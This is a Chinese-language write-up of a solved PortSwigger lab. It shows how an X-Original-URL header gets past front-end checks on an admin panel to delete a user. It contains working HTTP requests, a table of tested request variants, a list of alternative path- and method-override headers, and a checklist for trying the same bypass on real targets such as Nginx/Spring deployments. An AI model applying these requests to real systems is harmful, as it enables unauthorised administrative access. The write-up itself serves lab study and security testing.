# Mystery Lab 04：URL 鉴权绕过（X-Original-URL）（Solved）

| 项 | 内容 |
|---|---|
| 靶场 | PortSwigger Web Security Academy · Mystery challenge |
| 实例 | `0ae400bd03072a6280dcee9e005a002a.web-security-academy.net` |
| 目标 | 进后台删掉 `carlos` |
| 结果 | **Solved**（`carlos` 从后台消失，首页 `Solved`） |
| 手法 | `X-Original-URL: /admin` 让前端按 `/` 放行、后端按 `/admin` 路由 |

## 一、利用链

### 1. 前端只认请求行

```
GET /admin
→ 403 "Access denied"（15 字节）
```

### 2. 把真实路径放进 `X-Original-URL`

```
GET / HTTP/1.1
Host: <LAB>
X-Original-URL: /admin
→ 200  3218 字节，后台面板
   href="/admin/delete?username=wiener"
   href="/admin/delete?username=carlos"
```

前端看到的是 `GET /`（公开路径），后端按 `X-Original-URL` 取真实路径 → 鉴权与路由用的不是同一个字段。

### 3. 删人

```
POST / HTTP/1.1
Host: <LAB>
X-Original-URL: /admin/delete
Content-Type: application/x-www-form-urlencoded

username=carlos
→ 302
```

```
GET / + X-Original-URL: /admin  → 面板里已无 carlos
首页 → Solved
```

## 二、请求形态矩阵（实测）

| 形态 | 结果 |
|---|---|
| `GET /admin` | 403 `Access denied` |
| `GET /` + `X-Original-URL: /admin` | **200 后台面板** |
| `GET /` + `X-Rewrite-URL: /admin` | 200 首页（后端不认这个头） |
| `GET /admin` + `X-Original-URL: /admin` | 403（请求行仍被前端拦） |
| `GET /` + `X-Original-URL: /admin/delete?username=carlos` | 400 `Missing parameter 'username'`（头里的 query 被丢） |
| `GET /x?username=carlos` + `X-Original-URL: /admin/delete` | **302**（query 在请求行上才被后端取到） |
| `POST /` + `X-Original-URL: /admin/delete` + body `username=carlos` | **302**（最稳） |

两条可用形态：**query 放请求行（路径随便给个 `/x`）** 或 **参数放 POST body**；把 query 塞进 `X-Original-URL` 会被后端丢掉参数。

## 三、为什么成立

| 环节 | 机制 |
|---|---|
| 鉴权点 | 前端按 `request-line path` 判断 `/admin`，命中就 403 |
| 路由点 | 后端（反向代理/框架）优先用 `X-Original-URL` 覆盖路径 |
| 结果 | 两个组件对"这个请求访问的是哪个 URL"理解不一致 → 鉴权绕过 |

同类可替换的头（真实环境里挨个试）：

```
X-Original-URL  X-Rewrite-URL  X-Forwarded-Prefix  X-Forwarded-Uri
X-Original-Path Request-Uri     X-HTTP-Method-Override（改方法而非路径）
```

## 四、证据

| 编号 | 内容 | 获取方式 |
|---|---|---|
| E1 | 直接访问被拒 | `GET /admin` → 403 `Access denied` |
| E2 | 头覆盖路径生效 | `GET /` + `X-Original-URL: /admin` → 200，含 `/admin/delete?username=carlos` |
| E3 | 删除执行 | `POST /` + `X-Original-URL: /admin/delete` + body → 302 |
| E4 | 判分 | 面板无 carlos，首页 `Solved`（`runs/_data/m4_home.html`） |

证据文件：`runs/_data/m4_recon.py`、`m4_urlaccess.py`、`m4_matrix.py`、`m4_verify.py`、`m4_home.html`。

## 五、可迁移到真实目标

```
① 找到被 403/401 挡住的管理路径：/admin /manage /console /actuator
② 对同一目标发「公开路径 + 覆盖头」：
   GET / HTTP/1.1
   X-Original-URL: /admin
   X-Rewrite-URL:  /admin
   X-Forwarded-Prefix: /admin
③ 200 且返回管理页 → 鉴权在代理层，路由在后端，直接绕过
④ 敏感动作（删除/改配置）用 POST body 传参，避开代理对 query 的重写
⑤ 顺手试方法覆盖：GET /admin 403 时用 POST / 加 X-HTTP-Method-Override: GET
```

真实环境里这种失配常见于 **Nginx/HAProxy 做鉴权 + Spring/Tomcat 做路由**、或者 **API 网关 + 老框架** 的组合。

## 六、教训

1. **403 不是终点，是"换个字段"的信号**。请求行被拦，就把路径搬到头部、query 搬到 body，逐个试。
2. **query 放头里会被丢**。第一次把 `?username=carlos` 塞进 `X-Original-URL` 得到 `400 Missing parameter 'username'`，这是"后端确实处理了请求但没拿到参数"，不是"绕过失败"——把参数挪到请求行或 body 立刻 302。
3. **302 不能单独当成功证据**。同形态下不存在的用户也回 302，判定必须回到"后台列表里 carlos 消失 + 首页 Solved"。
4. **同一个 lab 的两个前端节点行为可能不一致**：相同请求出现过 400 和 302，复现时以 body 形态为准，别把偶发当成结论。
